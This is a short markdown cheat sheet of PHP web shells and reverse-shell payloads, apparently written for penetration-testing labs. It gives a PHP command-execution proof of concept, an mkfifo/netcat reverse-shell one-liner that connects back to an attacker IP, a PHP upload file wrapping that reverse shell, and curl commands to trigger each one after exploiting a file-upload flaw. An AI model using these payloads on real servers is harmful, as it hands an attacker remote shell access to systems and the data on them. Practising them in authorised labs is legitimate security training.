
# PHP Web Shells & Reverse Shell Payloads

> **Quick Placeholder Guide (Change these values for your lab):**
> - `<ATTACK_IP>`: Your Kali VPN (`tun0`) IP address (e.g., `10.10.14.2`).
> - `<PORT>`: Listening port number on your Kali machine (e.g., `4444` or `9443`).
> - `<TARGET_URL>`: Full URL path to your uploaded PHP shell (e.g., `http://10.129.42.190/nibbleblog/content/private/plugins/my_image/image.php`).

---

## 1. PHP Command Execution Test (Proof of Concept)
**How to Use:** Save this snippet inside a `.php` file (e.g., `shell.php`) and upload it through a vulnerable file upload feature (like CMS plugins or media uploaders). Visit the uploaded file URL or run `curl` to confirm Remote Code Execution (RCE) and see which user the web server runs as.

**PHP Payload (`shell.php`):**
~~~php
<?php system('id'); ?>
~~~

**Trigger Execution via `cURL` (Kali):**
~~~bash
curl <TARGET_URL>
~~~

---

## 2. Bash Reverse Shell One-Liner (`mkfifo` + `nc`)
**How to Use:** Use this universal Linux reverse shell one-liner when you already have command execution on a target Linux machine and want it to connect back to your Netcat listener on Kali.

**Target Linux (Direct Command Execution):**
~~~bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <ATTACK_IP> <PORT> >/tmp/f
~~~

---

## 3. PHP Reverse Shell Script (Web Upload RCE)
**How to Use:** Save this code as a `.php` file, replace `<ATTACK_IP>` and `<PORT>`, upload it to the target web server, start your Netcat listener on Kali, and open `<TARGET_URL>` in Firefox or via `curl` to catch a shell.

**PHP Reverse Shell (`revshell.php`):**
~~~php
<?php system ("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <ATTACK_IP> <PORT> >/tmp/f"); ?>
~~~

**Trigger Reverse Shell via `cURL` (Kali):**
~~~bash
curl <TARGET_URL>
~~~
